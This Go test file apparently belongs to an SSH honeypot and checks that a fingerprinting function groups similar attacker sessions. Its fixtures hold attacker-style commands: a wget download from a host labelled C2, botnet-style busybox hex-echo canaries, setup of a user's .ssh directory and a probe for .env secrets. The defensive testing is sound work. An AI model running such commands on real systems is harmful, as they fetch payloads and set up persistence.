package fingerprint

import (
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
)

func TestInteraction(t *testing.T) {
	ssh := func(user, ip string, cmds ...string) *ingest.SessionBundle {
		b := &ingest.SessionBundle{AuthMethod: "password", User: user, Password: user + "1", RemoteIP: ip, ClientVersion: "SSH-2.0-" + user}
		for _, c := range cmds {
			b.Events = append(b.Events, ingest.Event{Kind: "exec", Input: c})
		}
		return b
	}
	visit := func(out string) *ingest.SessionBundle {
		return &ingest.SessionBundle{AuthMethod: "https/visit", LoginCommand: "GET /a", Events: []ingest.Event{{Kind: "http", Input: "GET /a", Output: out}}}
	}
	same := []struct {
		name string
		a, b *ingest.SessionBundle
	}{
		{"credentials, address, C2", ssh("root", "1.2.3.4", "wget http://5.6.7.8/x", "id"), ssh("admin", "9.9.9.9", "wget http://8.8.8.8/y", "id")},
		{"usernames in commands", ssh("ubuntu", "1.2.3.4", "passwd ubuntu", "mkdir -p /home/ubuntu/.ssh"), ssh("deploy", "9.9.9.9", "passwd deploy", "mkdir -p /home/deploy/.ssh")},
		{
			"underscore-delimited hex canaries",
			ssh("root", "1.2.3.4", "echo check_32a61a75784a8cdb635942ed578c376f_top_status"),
			ssh("root", "5.6.7.8", "echo check_9f10b8e4c2a177630d15fe9a01234567_top_status"),
		},
		{
			"escaped hex echo canaries",
			ssh("admin", "1.2.3.4", `>/tmp/.x&&cd /tmp;/bin/busybox echo -e '\x4c\x4f\x4b\x43\x44\x5a'`),
			ssh("root", "5.6.7.8", `>/tmp/.x&&cd /tmp;/bin/busybox echo -e '\x59\x4f\x51\x4d\x44\x45'`),
		},
		{"concurrent exec reorder", ssh("root", "1.2.3.4", "uname -a", "cat /proc/uptime", "free -m"), ssh("db", "5.6.7.8", "free -m", "uname -a", "cat /proc/uptime")},
		{"retried script", ssh("root", "", "id", "uname -a"), ssh("root", "", "id", "uname -a", "id", "uname -a")},
		{"empty logins", ssh("root", "1.1.1.1"), ssh("pi", "2.2.2.2")},
		{
			"visits at other times",
			visit("1 request(s) to port 443 that ran nothing, x\nUser-Agent: z\n\n20:13:35 GET /a 200 host=1.1.1.1\n"),
			visit("2 request(s) to port 443 that ran nothing, y\nUser-Agent: q\n\n01:02:03 GET /a 404 host=2.2.2.2\n01:02:04 GET /a 404\n"),
		},
	}
	for _, tt := range same {
		if a, b := Interaction(tt.a), Interaction(tt.b); a != b || len(a) != 64 {
			t.Errorf("%s: %s != %s", tt.name, a, b)
		}
	}
	different := []struct {
		name string
		a, b *ingest.SessionBundle
	}{
		{"commands", ssh("root", "", "id"), ssh("root", "", "whoami")},
		{"protocol", ssh("root", ""), &ingest.SessionBundle{AuthMethod: "telnet"}},
		{
			"visit paths",
			visit("1 request(s) to port 443 that ran nothing, x\n\n20:13:35 GET /a 200\n"),
			visit("1 request(s) to port 443 that ran nothing, x\n\n20:13:35 GET /.env 200\n"),
		},
		{"uploads", &ingest.SessionBundle{Samples: []ingest.Sample{{SHA256: "aa"}}}, &ingest.SessionBundle{Samples: []ingest.Sample{{SHA256: "bb"}}}},
	}
	for _, tt := range different {
		if Interaction(tt.a) == Interaction(tt.b) {
			t.Errorf("%s: hashes match", tt.name)
		}
	}
}
